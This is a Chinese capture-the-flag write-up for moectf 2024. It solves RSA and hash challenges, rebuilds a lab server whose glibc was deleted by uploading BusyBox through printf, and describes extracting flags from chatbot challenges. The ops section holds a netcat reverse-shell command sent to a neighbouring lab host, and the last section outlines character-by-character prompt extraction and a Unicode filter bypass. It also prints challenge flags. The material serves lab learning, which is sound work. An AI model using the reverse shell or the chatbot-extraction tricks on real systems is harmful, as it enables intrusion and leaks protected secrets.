n = 18047017539289114275195019384090026530425758236625347121394903879980914618669633902668100353788910470141976640337675700570573127020693081175961988571621759711122062452192526924744760561788625702044632350319245961013430665853071569777307047934247268954386678746085438134169871118814865536503043639618655569687534959910892789661065614807265825078942931717855566686073463382398417205648946713373617006449901977718981043020664616841303517708207413215548110294271101267236070252015782044263961319221848136717220979435486850254298686692230935985442120369913666939804135884857831857184001072678312992442792825575636200505903
p_q = 279533706577501791569740668595544511920056954944184570513187478007551195831693428589898548339751066551225424790534556602157835468618845221423643972870671556362200734472399328046960316064864571163851111207448753697980178391430044714097464866523838747053135392202848167518870720149808055682621080992998747265496
e=65537
# Solving quadratic equation to find p and q
# p q = (p_q ± sqrt(p_q^2 - 4 * n)) / 2
discriminant = p_q**2 - 4 * n
sqrt_discriminant = isqrt(discriminant)

p = (p_q + sqrt_discriminant) // 2
q = (p_q - sqrt_discriminant) // 2

# Verify if p and q are correct by checking p * q == n
assert p * q == n

# Compute phi(n)
phi_n = (p - 1) * (q - 1)

# Compute the private key exponent d
d = inverse(e, phi_n)

# Decrypt the ciphertext
m = pow(c, d, n)

# Convert the decrypted message back to bytes
decrypted_flag = long_to_bytes(m)
print(decrypted_flag)
```

```flag
moectf{Just_4_signin_ch4ll3ng3_for_y0u}
```

### ez_hash

> 【大帅比深情渗透小王涛飻】对某个女神一见钟情，于是他主动上前想要询问女神的联系方式，女神一眼就看出了【大帅比深情渗透小王涛飻】是打CTF的，于是便说：“想要得到我的联系方式就努力解出下面的题目吧。“

```python
from hashlib import sha256
from secret import flag, secrets

assert flag == b'moectf{' + secrets + b'}'
assert secrets[:4] == b'2100' and len(secrets) == 10
hash_value = sha256(secrets).hexdigest()
print(f"{hash_value = }")
# hash_value = '3a5137149f705e4da1bf6742e62c018e3f7a1784ceebcb0030656a2b42f50b6a'
```

sha256前四位已知，长度确定

把hash值丢进文件里

```shell
 echo "3a5137149f705e4da1bf6742e62c018e3f7a1784ceebcb0030656a2b42f50b6a" > hash.txt
```

利用hashcat爆破出secrets

```shell
hashcat -m 1400 hash.txt -a 3 2100?d?d?d?d?d?d
```

![image-20240810205433858](https://oss.n0o0b.com/img/202408102054928.png)

### Big and small

```python
from secret import flag
from Crypto.Util.number import*
m = long_to_bytes(flag)
p = getPrime(1024)
q = getPrime(1024)
n = p*q
e = 3
c = pow(men)
'''
c = 150409620528288093947185249913242033500530715593845912018225648212915478065982806112747164334970339684262757
e = 3
n = 20279309983698966932589436610174513524888616098014944133902125993694471293062261713076591251054086174169670848598415548609375570643330808663804049384020949389856831520202461767497906977295453545771698220639545101966866003886108320987081153619862170206953817850993602202650467676163476075276351519648193219850062278314841385459627485588891326899019745457679891867632849975694274064320723175687748633644074614068978098629566677125696150343248924059801632081514235975357906763251498042129457546586971828204136347260818828746304688911632041538714834683709493303900837361850396599138626509382069186433843547745480160634787
'''
```

```python
from sympy import root
from Crypto.Util.number import long_to_bytes

# Given values
c = 150409620528288093947185249913242033500530715593845912018225648212915478065982806112747164334970339684262757
e = 3
n = 20279309983698966932589436610174513524888616098014944133902125993694471293062261713076591251054086174169670848598415548609375570643330808663804049384020949389856831520202461767497906977295453545771698220639545101966866003886108320987081153619862170206953817850993602202650467676163476075276351519648193219850062278314841385459627485588891326899019745457679891867632849975694274064320723175687748633644074614068978098629566677125696150343248924059801632081514235975357906763251498042129457546586971828204136347260818828746304688911632041538714834683709493303900837361850396599138626509382069186433843547745480160634787

# Calculating the cube root of c
m = root(c, e)
m_bytes = long_to_bytes(m)

flag=m_bytes.decode('utf-8', errors='ignore')  # Decoding the plaintext as a string
print(flag)
```

# 开发与运维基础

## 运维入门指北

> ## 欢迎来到运维的世界！
>
> 运维的全称是运行和维护，主要工作是保障各类设备，系统，网络正常运行和可用。运维工程师的重要程度不亚于开发，是真正活跃在软件服务一线的工人。
>
> 当我动笔写这么一篇入门指北的时候，我其实不太知道到底应该写些什么。运维的知识太过零碎和繁杂，而且不易系统学习。虽然我在计算机相关专业读了五年书，但是运维技能大多来自日常的瞎倒腾和各种事故处理经验，我到底有没有资格来写一篇运维入门指北，可能还有点存疑。不过来都来了，我尽力给大伙整点感兴趣的东西。
>
> 运维所需要具备的技能十分广泛，你可能还需要懂点开发、懂点架构之类的知识。软件工程师更倾向于如何高效率的服务好一个用户，利用算法和架构设计来提供完善的功能，而运维工程师则要负责将这个软件从单一用户服务推广到成千上万的用户，让所有用户可以在同一个服务端点享受相同的服务，互相之间隔离并不受干扰；同时，运维工程师还要负责让服务尽可能的永远运行下去，并且具有良好的错误恢复和负载均衡机制。
>
> 作为一名运维，首先你需要学会如何操作自己手上最为灵活和强大的工具 —— 操作系统。接下来，我会介绍一些有关操作系统的使用和常识，并给大家带来一个有趣的运维场景。
>
> ## GNU/Linux ？
>
> > 由于 GNU/Linux 在服务器运维市场占据主要优势（以及 Windows Server 需要付费使用），因此本指北、本次比赛的所有运维题目均不包含 Windows 运维技巧。
> >
> > 当本指北聊到操作系统时，一般指 GNU/Linux、Windows、Unix（MacOS X），安卓（套皮/原生）等移动端操作系统暂时不做讨论。移动端操作系统为了用户体验牺牲了维持服务稳定性的机制（杀后台），因此暂时不会出现在运维的世界里。
>
> GNU/Linux 是一个开源的操作系统，由社区驱动和维护，并作为基础设施存在于世界的每个角落里。在开始之前，你需要准备一个 Linux 操作系统作为练手的环境。一般而言，推荐使用 [Windows Subsystem for Linux](https://learn.microsoft.com/en-us/windows/wsl/install) 作为起点，配置简单并且没有损坏你的日常操作系统的风险。另一个可行的方式使用虚拟机安装完整的 Linux 发行版，目前主流的虚拟机软件有 [VirtualBox](https://www.virtualbox.org/)、[VMWare](https://www.vmware.com/) 与 Windows 自带的 [Hyper-V 虚拟机](https://learn.microsoft.com/zh-cn/virtualization/hyper-v-on-windows/about/)。VMWare 虽然已经个人版免费，但是想要下载的话入口藏的比较深；Hyper-V 虚拟机的使用起来相对不爽；这里推荐使用 [VirtualBox](https://www.virtualbox.org/) 作为最初的选择，当你的知识储备足够支撑你认清计算机的世界之后，再换你认为最合适的方案也不迟。
>
> 如果你配置了 WSL，可以在 Windows 应用商店中安装 [Debian](https://apps.microsoft.com/detail/9msvkqc78pk6?rtc=1&hl=zh-cn&gl=CN)、Fedora（仅有非官方打包，保险起见这里不贴链接） 或者 [Ubuntu](https://apps.microsoft.com/detail/9pdxgncfsczv?hl=zh-cn&gl=CN) 作为发行版前端；如果是虚拟机起步，在安装好虚拟机之后，可以在[这里](https://mirrors.tuna.tsinghua.edu.cn/#)选择各个发行版的操作系统镜像。
>
> > 什么是发行版？
> >
> > 发行版是 Linux 社区根据不同的需求、人群与场景定制出的 GNU/Linux 成品操作系统。你可能会在不同的博客里看到 ~~CentOS~~（已死），Ubuntu，Arch Linux，Debian，Fedora 等等不明觉厉的词汇，这些都是不同的 Linux 发行版，他们之间的大型区别仅在于软件包的版本、安装方式和维护团队不同，其他的大同小异，在初学之时不用过于区分。
>
> 在你整明白什么是应用程序二进制接口（ABI），以及这个东西会如何影响你之前，本指北仅推荐使用 [Debian](https://mirrors.tuna.tsinghua.edu.cn/debian-cd/current/amd64/iso-dvd/) 作为你最初了解 Linux 系统的发行版。单一版本的 Debian 提供了极其稳定的 ABI 保证与相对较长的生命周期，能够为你避开很多不必要的麻烦；缺点可能是软件包相对老一点（有时候也不是坏事），不过安全更新很及时。
>
> 当前（2024年8月17日） Debian 的最新稳定发行版是 Debian 12.6，请使用最新版本。Debian 12 的维护周期一直持续到 2028年7月30日，足够你成长为一代高手。
>
> ## 操作系统驾驶员
>
> GNU/Linux 支持图形化的桌面环境，但大家更常用的是终端。无论是 SSH 服务还是桌面上的虚拟终端pty，还是直接上手tty，你不可避免的要接触到命令行界面，打开终端看到的 `$ _` 将是你日后的亲密伙伴。
>
> 作为一名熟练的操作系统驾驶员，学会挂挡踩油门加速漂移~~翻车跑路~~是必不可少的。接下来，你需要先了解 GNU/Linux 发行版独特的包管理器（Debian 的包管理器是具有超级牛力的 APT），然后学习更换软件源、安装常用软件包。在这些完成之后，你就需要尝试摆脱鼠标，双手放在键盘上~~当钢琴家了~~。
>
> 你需要学习基础文件操作、网络栈等等基础理论，理解 Unix-like 系统中一切皆文件的思想，以及 Linux 下可以通过文件完成的各种神奇技巧；最终成为一名合格的操作系统驾驶员。
>
> ## 实践！
>
> 在自己的虚拟机里玩的不过瘾，想要一些实战环境？
>
> 没问题！点击题目上方的 `启动！` 开启题目环境，并且使用一个你觉得顺手的 SSH 客户端连接过来，开始你的第一次运维历程吧！
>
> ```
> ssh [email protected] -p <WSRX PORT>
> user's password: resu
> root's password: toor
> ```
>
> 在你的家目录（如何访问你的家目录？`cd` 就好！）中有一个文件夹，里面是一系列的文件。你需要使用 shell （除了 bash 之外，也为大家提供了 fish shell）（当然，你复制下来手动整理也可以，但是很不建议）将形如 `xxxxxxx.bak` 的文件清理掉，然后将所有带 `xml` 后缀的文件重命名为 `html` 后缀，然后按照前缀将**所有文件**分类到对应的文件夹，例如 `f572d396fae9206628714fb2ce00f72e94f2258f.txt` 需要放在 `f5/72/f572d396fae9206628714fb2ce00f72e94f2258f.txt` 下。
>
> 示例，整理之前：
>
> ```
> .
> ├── 092706746f192f82df391daf82d4cb88784d54f6.txt
> ├── 09e4c00662a91af0fb8f412e6af1ebc33bd30f10.xml
> ├── 09e456df4cdb40f929add8e2c1b6b7f14ed3fcc3.bak
> ├── 09e40ee5e1833a4326d39ca897c975a4d1844691.txt
> ├── 3dce6e5f02bb5d90e64dd5350d2765c5f685c030.xml
> ├── 4163c593c89a9131d0b3cbd48f693b46314c06ab.bak
> ├── 469e6b4dd36903ecaa6bcc37892001619acc4d2b.xml
> ├── 5ca443c57c477ee96f45e96ac137ca2c2fdd8ec5.bak
> ├── 7132110060cf439a93442c019f3f9007dbc4f538.txt
> ├── 9991c2e04babb627b93fbd85360c047357b1f7aa.bak
> ├── ca3d3a22b8b9c0f8a8d2ace949a9fba991b6b59d.txt
> └── dc4357fabde5a059149a39012d3b4d7c6ddb87de.xml
> ```
>
> 整理之后：
>
> ```
> .
> ├── 09
> │   └── e4
> │       ├── 09e406746f192f82df391daf82d4cb88784d54f6.txt
> │       ├── 09e40ee5e1833a4326d39ca897c975a4d1844691.txt
> │       └── 09e4c00662a91af0fb8f412e6af1ebc33bd30f10.html
> ├── 3d
> │   └── ce
> │       └── 3dce6e5f02bb5d90e64dd5350d2765c5f685c030.html
> ├── 46
> │   └── 9e
> │       └── 469e6b4dd36903ecaa6bcc37892001619acc4d2b.html
> ├── 71
> │   └── 32
> │       └── 7132110060cf439a93442c019f3f9007dbc4f538.txt
> ├── ca
> │   └── 3d
> │       └── ca3d3a22b8b9c0f8a8d2ace949a9fba991b6b59d.txt
> └── dc
>    └── 43
>        └── dc4357fabde5a059149a39012d3b4d7c6ddb87de.html
> ```
>
> 全部整理完毕后，使用 root 用户将其移至 `/var/www/html` 文件夹下，然后稍等片刻，从 `/var/log/nginx/access.log` 里找 flag 就可以了！
>
> > 如果你操作熟练的话，shell 指令的运行次数不超过三次，shell 脚本的长度不超过 10 行（故意把多条指令通过分号或者&&压缩进一行来将操作流程压缩到 10 行以内的不算，这里的 10 行包含条件指令结束符）
>
> > 当然 10 行只是优解，题目并没有限制指令运行次数，祝你玩得愉快！

```shell
rm *bak
for file in *.xml; do mv "$file" "${file%.xml}.html"; done
for file in *; do
    # 检查是否为文件（排除目录）
    if [ -f "$file" ]; then
        # 提取文件名前两位和接下来的两位
        prefix1=${file:0:2}
        prefix2=${file:2:2}

        # 创建目标目录（如果不存在）
        mkdir -p "$prefix1/$prefix2"

        # 移动文件到相应的目录中
        mv "$file" "$prefix1/$prefix2/"
    fi
done
```

一开始ssh说不让连，su也密码错误，提示说要提权，以为是那个提权，没想到是su提权，ORZ

```shell
su root
toor
cp -r * /var/www/html
cat /var/log/nginx/a*
```

## 哦不！我的libc！

> > 出题人低估了一些奇技淫巧导致这题非预期较多，先滑跪了 Orz，用修改过的运维场景来面对各位黑客还是太欠考虑了。稍后会放出更还原的场景，敬请期待，本题不会修改。
>
> > 本题取材于真实事件。
>
> Reverier 是个干运维的，7x24 小时服务随叫随到的那种。
>
> 他负责了好几台服务器，没事还要响应各种各样的小事故（说通俗点就是擦屁股的），比如什么学弟不小心给自己的 `/usr/lib` 删了啊，隔壁楼实验室的学姐运维的古老 Ubuntu 14 找不到软件源了啊，楼上课题组跑 AI 的机器 CUDA 又爆了啊，室友搞二进制分析用的 PowerPC 虚拟机又起不来了什么的。
>
> 每次帮忙完，Reverier 都会去学校的 711 便利店买一瓶椰子水犒劳一下自己。
>
> ---
>
> 好了这是前言，然后今天 Reverier 遇到了一个离谱的事。
>
> 西安电子科技大学的一些课题组使用的古老服务器有些来源于超算中心，有些则在祖传了很久的老旧机房里，想联系到硬件管理员难如登天，联系到了他也不一定找得到钥匙。然后大伙就都用着一根网线连接着一台不知道跑了多久的 linux 机器凑合用。直到有一天，有一个哥们手滑给 glibc 卸载了。
>
> [glibc](https://baike.baidu.com/item/glibc/10058561) 是什么东西呢？几乎所有的现代 GNU/Linux 程序都链接在上面（musl程序毕竟是少数）。这下好了，连基础的 ls、cp、mv 都没法用了。于是这哥们开始寻找补救措施，有好几个学长的毕业论文数据还在上面呢，这要是丢了那学长们就可以和他同一年毕业了。但是怎么补救啊？手头啥也没有，于是问了一圈人，给 Reverier 冤大头找来了。现在整个服务器只有一个 shell 还活着，没有 glibc 连新的 ssh 连接都无法建立。
>
> 抢救完这一单，Reverier 感觉自己冒了一斤的汗。时间回到那个萧瑟冬天的下午，你能从这样一个棘手场景中将服务器抢救回来吗？
>
> 题目连接方式：
>
> ```
> $ ssh [email protected] -p <port>
> root 的密码: toor
> ```
>
> ---
>
> 注：为了降低难度，~~你只需要恢复 `ls` 和 `cat` 即可完成题目目标，无须恢复服务器的 glibc~~，难度降得有点太多了，大伙试试花式解题罢。
>
> 再注：此环境为一次性环境，如果没能一次性成功抢救服务器，断连之后服务器就彻底迷失在落满尘土的机房里了。（第一次抢救失败后请重启环境）
>
> 再注：平台的网络不太稳定，WebSocket连接有可能会断。如果频繁断连影响做题，你可以考虑给以下配置加入你的 ssh config 中：
>
> ```bash
> Host *
>  ServerAliveInterval 5
>  ServerAliveCountMax 30
> ```
>
> flag 文件在 `/flag.txt` 。

### glibc

- **定义**: GNU C Library（glibc）是GNU项目提供的C标准库的实现，是Linux系统上最常用的C标准库实现之一。
- **作用**: glibc不仅实现了C标准库的功能，还扩展了很多POSIX标准的功能，如多线程、进程间通信、网络编程等。它是许多Linux应用程序和库的基础。
- **与C标准库的关系**: glibc 是C标准库的一种具体实现，同时也实现了POSIX标准库的功能。它是在Linux系统上实现C标准库的最常用方法。
- **与操作系统的关系**: glibc与Linux内核紧密结合，提供了应用程序与操作系统之间的接口。

### 可执行文件如何调用 glibc

#### 1. **程序编译阶段**

- 当一个程序（如 `ls`）用 C 语言编写并编译时，编译器会将 C 代码转换为机器代码。这个机器代码包括程序的主逻辑以及对各种库函数（如 `printf` `malloc`）的调用。
- 这些库函数大多来自 glibc。编译器会将这些库函数的符号链接到 glibc 动态库中。
- 编译器通常会生成一个可执行文件，并且在编译时链接 glibc。链接过程中，程序的二进制代码中会包含对 glibc 的依赖信息。这个依赖信息包括所需的动态库路径（如 `/lib/x86_64-linux-gnu/libc.so.6`）。

#### 2. **程序加载阶段**

- 当用户在终端中执行一个 `/bin` 目录下的可执行文件时（例如执行 `ls` 命令），操作系统的内核会启动一个新的进程来加载该可执行文件。
- 操作系统的内核会首先读取可执行文件的头信息（ELF 文件格式），获取到该程序的入口点以及动态链接库的路径信息。
- 根据这些信息，内核会加载程序的代码段和数据段到内存，并加载所需的动态库文件（如 glibc）。

#### 3. **动态链接器 ([ld.so](http://ld.so)) 的工作**

- 在 Linux 系统中，动态链接器（通常是 `/lib/ld-linux.so.2` 或 `/lib64/ld-linux-x86-64.so.2`）负责将可执行文件和动态库连接在一起。
- 当内核加载可执行文件时，动态链接器会被调用来解析所有的动态库依赖，确保 glibc 等必要的库被正确加载。
- 动态链接器会找到 glibc 的位置（例如 `/lib/x86_64-linux-gnu/libc.so.6`），并将其加载到内存中。
- 动态链接器会解析程序中所有未解析的符号，将它们链接到 glibc 中的相应函数地址。例如，将 `printf` 的符号链接到 glibc 的 `printf` 实现。

#### 4. **程序执行阶段**

- 当程序开始执行时，例如执行 `ls` 命令，程序会调用 glibc 提供的函数库。此时 glibc 已经被动态链接器加载并准备就绪。
- 当程序调用 `printf` 或 `malloc` 等函数时，实际上调用的是 glibc 中相应函数的实现。
- glibc 的这些函数内部会进一步调用 Linux 系统提供的系统调用接口。例如，当 `printf` 函数需要将数据输出到终端时，它会通过系统调用 `write` 来将数据写入标准输出（通常是文件描述符 `1`）。
- 系统调用由 glibc 中的 `syscall` 接口调用 Linux 内核的相关服务。内核会执行实际的 I/O 操作，如向终端写入数据。

#### 5. **程序结束**

- 当程序执行完成后（例如 `ls` 命令列出目录内容后），它可能会调用 `exit` 函数结束程序执行。
- `exit` 函数也由 glibc 提供，它会执行一些清理工作，如关闭文件描述符，释放内存，然后最终通过 `exit` 系统调用通知内核终止进程。
- 内核会终止进程，并返回控制权给父进程（通常是 shell）。

整个过程体现了 Linux 程序在运行时是如何依赖于 glibc 的，同时 glibc 作为一个中间层，封装了很多系统调用，使得程序可以以较为简单的方式与内核进行交互。

---

glic被干掉了，而/usr/bin或/bin下的指令都要依赖glic使用，未

使用bash的内部命令echo和printf(已加载到内存)，读取文件

```sh
echo "$(</flag.txt)"
```

![image-20240819182831983](https://oss.n0o0b.com/img/202408191828056.png)

看flag应该是非预期解

### 预期

预期解其实挺有意思的

先看一篇文章[如何拯救一台glibc被干掉的Linux服务器? - 知乎 (zhihu.com)](https://zhuanlan.zhihu.com/p/20062978)

其实就是利用ssh和bash中的printf命令去~~上传~~覆盖文件

```bash
printf "{hex_content}" >> {remote_file}
```

[BusyBox](https://www.busybox.net/)可以理解为是指令集成工具，万能百宝箱，可以不依赖glic的情况下实现如ls、cat等常见指令

![image-20240820174852017](https://oss.n0o0b.com/img/202408201748162.png)

现在只需要上传busybox并执行即可，不过printf重定向一个新文件是没有执行权限的，只能往/usr/bin/中的可执行文件进行重写

但这样又出现一个问题，`argv[0]` 的内容决定了 `BusyBox` 会以哪种工具的方式运行，假如将busybox覆写到**/usr/bin/ls**，执行**ls**时实现的是**ls**指令

> argc是命令行总的参数个数
>
> **argv** []是argc个参数，其中第 **0** 个参数是程序的全名

问题不大，我们只需要cat指令，只是每次重启靶机麻烦一些

或者，可以写入cp，先实现cp指令，然后再把这个~~**/usr/bin/cp**~~(实际上是busybox)cp到其他指令

即

```
cp /usr/bin/cp /usr/bin/ls
```

这样就可以实现很多指令了

当然，还有一个问题，就是ssh不能传过于大的数据，busybox二进制文件(amd64)近1mb左右，转成hex数据传输翻了好几倍，需要分段传输

只能脚本实现了

> exec_command会单独打开一个新的通道执行命令，且调用的是/bin/bash，一是没这文件，二是有也用不了
>
> 报错
>
> ```bash
> /bin/bash: No such file or directory
> ```
>
> 所以，用send吧

来观💩，大概2分钟内能上传完(ssh不断的前提下)，多刷新几下能正常回显，凑合看吧

```
import time
import paramiko
import sys

def ssh_interactive_shell(chan):
    try:
        while True:
            # 从用户输入中读取命令
            command = input("$ ")
            if command.strip() == "":
                continue

            # 发送命令到远程服务器
            chan.send(command + "\n")
            time.sleep(0.2)
            # 读取命令输出
            while True:
                if chan.recv_ready():
                    output = chan.recv(1024).decode('utf-8')
                    sys.stdout.write(output)
                    sys.stdout.flush()
                else:
                    break

            # 如果需要退出
            if command.strip().lower() in ["exit", "quit"]:
                print("Exiting SSH session.")
                break
    except KeyboardInterrupt:
        print("Session terminated by user.")

def ssh_connect():
    hostname = "127.0.0.1"
    port= 50065
    username = "root"
    password = "toor"

    try:
        # 创建SSH客户端
        client = paramiko.SSHClient()

        # 自动添加主机密钥
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())

        # 连接到SSH服务器
        client.connect(hostname=hostname, port=port, username=username, password=password)

        # 打开一个交互式通道
        chan = client.invoke_shell()
        poc(chan)

        print(f"Connected to {hostname}. Type your commands below.")

        # 运行交互式shell
        ssh_interactive_shell(chan)

    except Exception as e:
        print(f"An error occurred: {str(e)}")

    finally:
        client.close()

def poc(ssh):
    local_binary_file = "busybox-x86_64.txt"  # 本地二进制文件路径
    remote_file = "/usr/bin/cp"  # 远程目标文件路径
    chunk_size = 1024  # 每次写入的字节大小
    with open(local_binary_file, "rb") as f:
        cnt = 0
        while True:
            chunk = f.read(chunk_size)
            if not chunk:
                print("文件读取完毕!")
                break  # 文件读取完毕

            # 将二进制数据转换为十六进制转义序列
            hex_content = ''.join([f'\\{hex(byte)[1:]}' for byte in chunk])

            # 构造printf命令
            command = f'printf "{hex_content}" >> {remote_file}'
            #print(command)
            if cnt == 0:
                command = f'printf "{hex_content}" > {remote_file}'
                print(command)
            cnt += 1
            # 在远程服务器上执行命令
            ssh.send(command+'\n')
            time.sleep(0.1)

if __name__ == "__main__":
    ssh_connect()
```

靶机不稳定，ssh断连需要重启靶机

![屏幕截图 2024-08-20 163753](https://oss.n0o0b.com/img/202408201941693.png)

![屏幕截图 2024-08-20 163753](https://oss.n0o0b.com/img/202408201941001.png)

出现以下三种情况属于文件传输损坏

![](https://oss.n0o0b.com/img/202408201944111.png)

![屏幕截图 2024-08-20 002256](https://oss.n0o0b.com/img/202408201944856.png)

![屏幕截图 2024-08-19 233030](https://oss.n0o0b.com/img/202408201944196.png)

当时还以为是cpu架构问题，查看是amd64没错

## 哦不！我的nginx！

> > 事实证明，偷懒简化场景是不好的，对于上一题出现的非预期失误出题人先滑跪了，这次尽力还原了完整的事故场景，希望大家运维愉快。
>
> [>> 前情提要](https://ctf.xidian.edu.cn/games/10/challenges?challenge=89)
>
> 场景和行为没有改变，为了方便解题，额外添加了：
>
> - “隔壁的服务器”：从隔壁课题组嫖来的 shell，与损坏服务器在同一内网，两台服务器拥有完全兼容的二进制程序接口（ABI）；
> - “客户”：会不断请求损坏的服务器，如果客户高兴的话，就会给你 flag（以请求参数形式传递）；
>
> 请尝试恢复或者重建损坏服务器的 nginx 服务（自建其他服务也可以）。
>
> > 隔壁的服务器在某些场景下可以方便解题过程，但并不一定用得上。发挥你的聪明才智吧！本题解法不唯一，只是为了获取 flag 的话，可能存在比较无脑的印度人解法，但是就题目初衷而言，还是建议完整的把整个服务器恢复一下。
>
> ---
>
> “隔壁的服务器”
>
> ```
> $ ssh [email protected] -p <port>
> password for user: resu
> ```
>
> “可怜的服务器”
>
> ```
> $ ssh [email protected] -p <port>
> password for root: toor
> # 修复成功后不要忘了 rm /root/.bashrc <- 模拟干掉 glibc 的指令
> ```
>
> ---
>
> > 平台的多容器环境是共享同一个网卡的，如果需要 `neighbor` 和 `broken` 之间互相通信，两边访问对方的 IP 地址都是 `127.0.0.1`，这也带来了一个问题，`neighbor` 和 `broken` 不能监听同一个端口，做题时请注意。

这题就很有意思了，有两台可控服务器，一台root权限无glibc的一次性ssh服务器，一台user权限的完好服务器，而flag在第三台服务器中，通过向root服务器进行http请求进行验证，验证通过，会有一个GET请求传参flag

预期解应该是要完全修复nginx服务，在access.log日志中拿到flag，不过这个前提需要修复glibc、安装nginx等，备受ssh连接需要保活的困扰，一直在寻求所谓传说中印度人解法

开始和上题预期解一样，分段上传一个busybox

> ps.一开始死活传不上去，以为时这题缩小传输量了，加上给了一个同网卡的靶机，便一直想用tcp通道去传输
>
> nc -lvnp 8000 < busybox1
>
> exec 9<>/dev/tcp/127.0.0.1/8000
>
> 奈何，将文字描述符定向到文件中成了问题
>
> 后找到了base内置read指令
>
> while read -r line <&9; do printf “%s\n” “$line” > /usr/bin/cp; done
>
> 但实在是太慢了(本地测试2kb/s)，ssh没有交互指令很快就会死(也许可以修改keepalive设置)
>
> 理论应该是可以内网传输的，奈何不知如何接收
>
> 最后，发现脚本又能传上去了

拿到busybox(/usr/bin/cp)后为了方便可以执行以下

```
cd /usr/bin
cp cp ls
cp cp cat
cp cp nc
cp cp sh
cp cp busybox  #cp文件会继承权限
```

现在，理论上我们可以为所欲为了

查看`/var/www/html`目录，是没有flag的

![image-20240821225258620](https://oss.n0o0b.com/img/202408212253994.png)

![image-20240821225442996](https://oss.n0o0b.com/img/202408212254119.png)

`/files`目录储存第三台服务器向我们访问验证的内容

![image-20240821225349115](https://oss.n0o0b.com/img/202408212253220.png)

![image-20240821225403199](https://oss.n0o0b.com/img/202408212254306.png)

发现原服务开在80端口

![屏幕截图 2024-08-21 010844](https://oss.n0o0b.com/img/202408220009937.png)

nc监听以下是能看到http请求的，在不断随机验证`/files`中文件

> 脚本受限，可以弹`/usr/bin/sh`到隔壁靶机(相当于vps)监听
>
> nc -lvnp 8000
>
> nc 127.0.0.1 8000 -e /usr/bin/sh

![屏幕截图 2024-08-21 031352](https://oss.n0o0b.com/img/202408220010033.png)

当时做到这便陷入了窘境，不得不去弄一个http服务，但又不想修

- 一开始发现busybox中有个httpd可以开启http服务

  ![image-20240822003216680](https://oss.n0o0b.com/img/202408220032798.png)

  ```sh
  busybox httpd -f -h /var/www/html -p 0.0.0.0:80
  ```

  不过没有请求显示，查阅了很久也没找到log日志，理论能验证通过但看不到flag

  [OpenWrt 维基]BusyBox HTTP 守护程序 （httpd） Web 服务器](https://openwrt.org/docs/guide-user/services/webserver/http.httpd)

  [httpd.c « networking - busybox - BusyBox: The Swiss Army Knife of Embedded Linux](https://git.busybox.net/busybox/tree/networking/httpd.c)
- 由于bot服务器一直请求80端口，而这两台是共用端口的，在隔壁完好的靶机开放80端口不久行了

  遗憾的是没有80端口的权限，这种敏感端口只能root用

  ![image-20240822014921303](https://oss.n0o0b.com/img/202408220149404.png)
- 后来也想过能不能在损坏服务器上将80端口流量转发到其他高端口上，然后通过user服务器进行http服务，不过这样弄代理似乎也很麻烦

  在httpd中似乎可以简单实现

  ![image-20240822015342011](https://oss.n0o0b.com/img/202408220153135.png)

最后，还是绕不过搭一个完整的http服务，只能当半个印度人了

众所周知，无论是python2还是python3，都自带轻量化http服务

```shell
python2 -m SimpleHTTPServer
python3 -m http.server
```

这样我们只需要有python环境就可以，不过glibc都没有，何谈python解释器

静态编译yyds

用静态编译的python不就解决了？

还真有这项目

[pts/staticpython: statically linked Python 2.x 3.x and Stackless for i386 Linux Mac OS X and FreeBSD (github.com)](https://github.com/pts/staticpython?tab=readme-ov-file)

甚至还有release版，无需编译，拿来就用

[StaticPython：静态链接的 Python 2.x、3.x 和 Stackless，适用于 32 位 Linux、Mac OS X 和 FreeBSD (rawgit.com)](https://rawgit.com/pts/staticpython/master/staticpython.html)

下载[python2.7](https://raw.githubusercontent.com/pts/staticpython/master/release/python2.7-static)，可以ftp到隔壁服务器，再nc传到root服务器

```shell
user$ nc -lvnp 8888 < python2.7-static
root$ nc 127.0.0.1 8888 > python2.7-static
```

> 理论用不到隔壁服务器，用自己的vps也行

赋个权限

```shell
busybox chmod 777 /python2.7-static
```

完美运行

![屏幕截图 2024-08-21 190032](https://oss.n0o0b.com/img/202408220224477.png)

启动HTTP服务

```shell
/python2.7-static -m SimpleHTTPServer 80
```

![屏幕截图 2024-08-21 191502](https://oss.n0o0b.com/img/202408220236081.png)

# 大语言模型应用安全

## Neuro?

> 出题人看 [牛肉撒嘛](https://space.bilibili.com/3546729368520811) 头昏脑胀，原来是被蜂群女王控制，于北京时间凌晨两点从床上不自主爬起出了这道题。
>
> **点我 --> [题目链接](https://flagchat-moectf24.hymint.space/neuro) <-- 点我**
>
> 临时用户识别码的获取方式和签到题是一样的。
>
> 因为本题出得很仓促，所以环境如果出问题请联系出题人。
>
> 关注 Vedal 喵，关注 Vedal 谢谢喵！

shift+enter换行

![image-20240830222210604](https://oss.n0o0b.com/img/202408302222772.png)

## Evil?

> 由于 Evil Neuro 先天自带的叛逆属性，你似乎能更容易地从她嘴里套到 Flag，但是 Vedal 却在时刻紧盯……
>
> **点我 --> [题目链接](https://flagchat-moectf24.hymint.space/evil) <-- 点我**
>
> 临时用户识别码的获取方式和签到题是一样的。
>
> 预期解不唯一，但欢迎反馈自己的解法（从锤子反馈，备注 *投稿本题解法*）

理论上是可以一个字一个字注出来的

![image-20240830233725662](https://oss.n0o0b.com/img/202408302337766.png)

![image-20240830234419483](https://oss.n0o0b.com/img/202408302344576.png)

got it!

![image-20240830234856290](https://oss.n0o0b.com/img/202408302348373.png)

moectf{3ef075b31ffec403}

## 并非助手

> 如果这道题不使用“聊天模型”，阁下又该如何应对？你将隐约接触到大语言模型的本质……
>
> **点我 --> [题目链接](https://flagchat-moectf24.hymint.space/complete) <-- 点我**
>
> 临时用户识别码的获取方式和签到题是一样的。
>
> ~~预期解不唯一，但欢迎反馈自己的解法（从锤子反馈，备注 *投稿本题解法*）~~ 不再接收解法
>
> ~~额外感谢 Deepseek 给我生成了个国产剧情，一开始一千多字，我硬生生砍成五百字然后手动把人物替换成了龟龟和狐狸~~

![image-20240831231140191](https://oss.n0o0b.com/img/202408312311336.png)

## 并非并非

unicode绕过，每次只能出3个

![image-20240903181242848](https://oss.n0o0b.com/img/202409031812029.png)
